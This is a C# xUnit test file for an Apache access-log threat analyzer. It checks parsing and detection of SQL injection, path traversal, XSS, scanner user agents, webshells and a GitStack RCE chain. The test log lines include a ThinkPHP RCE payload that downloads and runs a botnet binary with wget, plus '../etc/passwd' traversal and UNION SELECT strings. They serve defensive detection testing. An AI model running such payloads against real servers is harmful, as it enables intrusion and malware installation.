using System.IO;
using ApacheLogAnalyzer.Models;
using ApacheLogAnalyzer.Services;
using Xunit.Abstractions;

namespace ApacheLogAnalyzer.Tests;

public class AnalyzerTests(ITestOutputHelper output)
{
    private static string? TryGetSamplesDir()
    {
        var dir = AppContext.BaseDirectory;
        for (int i = 0; i < 8 && !string.IsNullOrEmpty(dir); i++)
        {
            var candidate = Path.Combine(dir, "samples");
            if (Directory.Exists(candidate))
                return candidate;
            dir = Directory.GetParent(dir)?.FullName;
        }
        return null;
    }

    [Fact]
    public void Parser_ShouldParse_Combined_Common_And_SpacesInExploitUrl()
    {
        var parser = new ApacheLogParser();

        var common = parser.ParseLine(
            "::1 - - [06/Jul/2019:06:40:46 -0700] \"GET /gitstack/ HTTP/1.1\" 302 -");
        Assert.NotNull(common);
        Assert.Equal("::1", common!.ClientIp);
        Assert.Equal("GET", common.Method);
        Assert.Equal("/gitstack/", common.PathOnly);
        Assert.Equal(302, common.StatusCode);
        Assert.Equal(0, common.ResponseBytes);

        var thinkPhp = parser.ParseLine(
            "178.47.232.191 - - [22/Jan/2019:04:54:22 +0330] \"GET /index.php?s=/index/\\x09hink\\x07pp/invokefunction&function=call_user_func_array&vars[0]=shell_exec&vars[1][]= 'wget http://185.244.25.221/bins/Yowai.x86 -O /tmp/Yowai; chmod 777 /tmp/Yowai; /tmp/Yowai Yowai.x86' HTTP/1.1\" 400 166 \"-\" \"Yowai/2.0\" \"-\"");
        Assert.NotNull(thinkPhp);
        Assert.Equal("178.47.232.191", thinkPhp!.ClientIp);
        Assert.Equal("GET", thinkPhp.Method);
        Assert.Equal("/index.php", thinkPhp.PathOnly);
        Assert.Contains("wget http://185.244.25.221/bins/Yowai.x86", thinkPhp.RawUrl);
        Assert.Equal("HTTP/1.1", thinkPhp.Protocol);
        Assert.Equal(400, thinkPhp.StatusCode);
        Assert.Equal("Yowai/2.0", thinkPhp.UserAgent);
    }

    [Fact]
    public void ThreatEngine_ShouldNotFalsePositive_OnDotsInNormalImageNames()
    {
        var parser = new ApacheLogParser();
        var engine = new ThreatDetectionEngine();

        var normalImage = parser.ParseLine(
            "192.15.6.66 - - [22/Jan/2019:04:36:51 +0330] \"GET /image/28109?name=h29-1...jpg&wh=200x200 HTTP/1.1\" 200 3186 \"-\" \"Dalvik/2.1.0\" \"-\"")!;

        var detections = engine.Analyze([normalImage]);
        Assert.Empty(detections);
    }

    [Fact]
    public void ThreatEngine_ShouldDetect_Sqli_Lfi_Xss_And_Scanner()
    {
        var parser = new ApacheLogParser();
        var engine = new ThreatDetectionEngine();

        var lines = new[]
        {
            "10.0.0.5 - - [10/Dec/2026:12:00:01 +0900] \"GET /item.php?id=1%20UNION%20SELECT%201,2,3 HTTP/1.1\" 200 4120 \"-\" \"sqlmap/1.7\" \"-\"",
            "10.0.0.6 - - [10/Dec/2026:12:00:02 +0900] \"GET /download.php?file=../../../../etc/passwd HTTP/1.1\" 200 1820 \"-\" \"Mozilla/5.0\"",
            "10.0.0.7 - - [10/Dec/2026:12:00:03 +0900] \"GET /search?q=<script>alert(1)</script> HTTP/1.1\" 200 500 \"-\" \"Mozilla/5.0\""
        };

        var entries = lines.Select((l, idx) =>
        {
            var e = parser.ParseLine(l, idx + 1, "test.log")!;
            e.GlobalIndex = idx + 1;
            return e;
        }).ToList();

        var detections = engine.Analyze(entries);

        Assert.Contains(detections, d => d.RuleId == "SIG-SQLI" && d.SourceIp == "10.0.0.5" && d.Severity == ThreatSeverity.Critical);
        Assert.Contains(detections, d => d.RuleId == "SIG-SCANNER-UA" && d.SourceIp == "10.0.0.5");
        Assert.Contains(detections, d => d.RuleId == "SIG-LFI-TRAVERSAL" && d.SourceIp == "10.0.0.6" && d.Severity == ThreatSeverity.Critical);
        Assert.Contains(detections, d => d.RuleId == "SIG-XSS" && d.SourceIp == "10.0.0.7");
    }

    [Fact]
    public async Task AnalyticsService_ShouldDetect_GitStackRceChain_InSampleLog()
    {
        var samplesDir = TryGetSamplesDir();
        if (samplesDir is null) return;
        var sampleFile = Path.Combine(samplesDir, "gitstack_access.log");
        if (!File.Exists(sampleFile)) return;
        var service = new AnalyticsService();

        var result = await service.AnalyzePathsAsync([sampleFile]);

        Assert.Equal(280, result.TotalRequests);
        Assert.Equal(0, result.TotalSkippedLines);
        Assert.Contains(result.Detections, d =>
            d.RuleId == "CHAIN-GITSTACK-RCE" &&
            d.Severity == ThreatSeverity.Critical &&
            d.SourceIp == "192.168.130.134" &&
            d.Description.Contains("CVE-2018-5955") &&
            d.Evidence.Count > 0 &&
            !string.IsNullOrWhiteSpace(d.Recommendation));
    }

    [Fact]
    public async Task AnalyticsService_ShouldAnalyze_EntireSamplesDirectory_AndExportReports()
    {
        var samplesDir = TryGetSamplesDir();
        if (samplesDir is null) return;
        var service = new AnalyticsService();
        var exporter = new ReportExportService();

        var result = await service.AnalyzePathsAsync([samplesDir], includeSubdirectories: true);

        Assert.True(result.LoadedFiles.Count >= 4);
        Assert.True(result.TotalRequests > 30000);
        Assert.True(result.UniqueIpCount > 100);
        Assert.True(result.StatusStats.Count >= 5);
        Assert.True(result.Timeline.Count > 0);

        // Verify key real threats across the 3 sample files
        Assert.Contains(result.Detections, d => d.RuleId == "CHAIN-GITSTACK-RCE" && d.SourceIp == "192.168.130.134");
        Assert.Contains(result.Detections, d => d.RuleId == "SIG-RCE-CMD" && d.SourceIp == "178.47.232.191");
        Assert.Contains(result.Detections, d => d.RuleId == "SIG-MALWARE-UA" && d.SourceIp == "178.47.232.191");
        Assert.Contains(result.Detections, d => d.RuleId == "SIG-CMS-PROBE");

        // Verify HTML and CSV export
        var tempHtml = Path.Combine(Path.GetTempPath(), $"apache_test_{Guid.NewGuid():N}.html");
        var tempCsv = Path.Combine(Path.GetTempPath(), $"apache_test_{Guid.NewGuid():N}.csv");
        try
        {
            await exporter.ExportHtmlReportAsync(result, tempHtml);
            await exporter.ExportDetectionsCsvAsync(result.Detections, tempCsv);

            var htmlContent = await File.ReadAllTextAsync(tempHtml);
            Assert.Contains("Apache 보안 위협 로그 분석 보고서", htmlContent);
            Assert.Contains("CVE-2018-5955", htmlContent);

            var csvContent = await File.ReadAllTextAsync(tempCsv);
            Assert.Contains("192.168.130.134", csvContent);
        }
        finally
        {
            if (File.Exists(tempHtml)) File.Delete(tempHtml);
            if (File.Exists(tempCsv)) File.Delete(tempCsv);
        }
    }

    [Fact]
    public async Task AnalyticsService_ShouldDetect_Threats_InVirtualShodanAttackLog()
    {
        var samplesDir = TryGetSamplesDir();
        if (samplesDir is null) return;
        var sampleFile = Path.Combine(samplesDir, "shodan_attack_access.log");
        if (!File.Exists(sampleFile)) return;
        var service = new AnalyticsService();

        var result = await service.AnalyzePathsAsync([sampleFile]);

        Assert.Equal(30, result.TotalRequests);
        Assert.Contains(result.Detections, d => d.SourceIp == "49.233.201.114" && d.RuleId == "SIG-SQLI");
        Assert.Contains(result.Detections, d => d.SourceIp == "49.233.201.114" && d.RuleId == "SIG-LFI-TRAVERSAL");
        Assert.Contains(result.Detections, d => d.SourceIp == "49.233.201.114" && d.RuleId == "SIG-RCE-CMD");
        Assert.Contains(result.Detections, d => d.SourceIp == "49.233.201.114" && d.RuleId == "SIG-SENSITIVE-FILE");
        Assert.Contains(result.Detections, d => d.SourceIp == "114.132.225.190" && d.RuleId == "SIG-WEBSHELL");
        Assert.Contains(result.Detections, d => d.SourceIp == "114.132.225.190" && d.RuleId == "BEHAV-BRUTEFORCE");
        Assert.Contains(result.Detections, d => d.SourceIp == "114.132.225.190" && d.RuleId == "CUSTOM-SSRF-METADATA");
    }

    [Fact]
    public async Task ShodanService_ShouldSkipPrivateIp_AndLookupTargetIpsWithCaching()
    {
        var shodan = new ShodanService();

        // Private IP should be blocked without API call
        var priv = await shodan.LookupHostAsync("192.168.130.134");
        Assert.False(priv.Success);
        Assert.Contains("사설", priv.ErrorMessage);

        // Live on-demand lookups only run when SHODAN_API is configured locally
        if (string.IsNullOrWhiteSpace(ShodanService.LoadApiKey(out _)))
            return;

        foreach (var ip in new[] { "49.233.201.114", "114.132.225.190" })
        {
            var first = await shodan.LookupHostAsync(ip);
            output.WriteLine($"=== Shodan Result: {ip} ===");
            output.WriteLine($"Success={first.Success}, Source={first.DataSource}, FromCache={first.FromCache}");
            output.WriteLine($"Org={first.Organization}, ISP={first.Isp}, ASN={first.Asn}, Location={first.LocationText}");
            output.WriteLine($"Ports={first.PortsSummaryText}");
            output.WriteLine($"Vulns={first.VulnsText}");
            if (!string.IsNullOrEmpty(first.ErrorMessage))
                output.WriteLine($"Note/Error={first.ErrorMessage}");
            foreach (var svc in first.Services.Take(5))
            {
                output.WriteLine($"  Port {svc.PortLabel}: {svc.ServiceSummary} | Server={svc.ServerHeader} | HTTP={svc.HttpStatus}");
                var preview = svc.HeaderDisplayText.Replace("\r\n", " | ").Replace("\n", " | ");
                output.WriteLine($"    Header: {(preview.Length > 180 ? preview[..180] + "..." : preview)}");
            }

            Assert.True(first.Success, $"Shodan lookup failed for {ip}: {first.ErrorMessage}");
            Assert.False(first.FromCache);

            // Second lookup must return cached result to save API credits
            var second = await shodan.LookupHostAsync(ip);
            Assert.True(second.Success);
            Assert.True(second.FromCache);
        }
    }
}
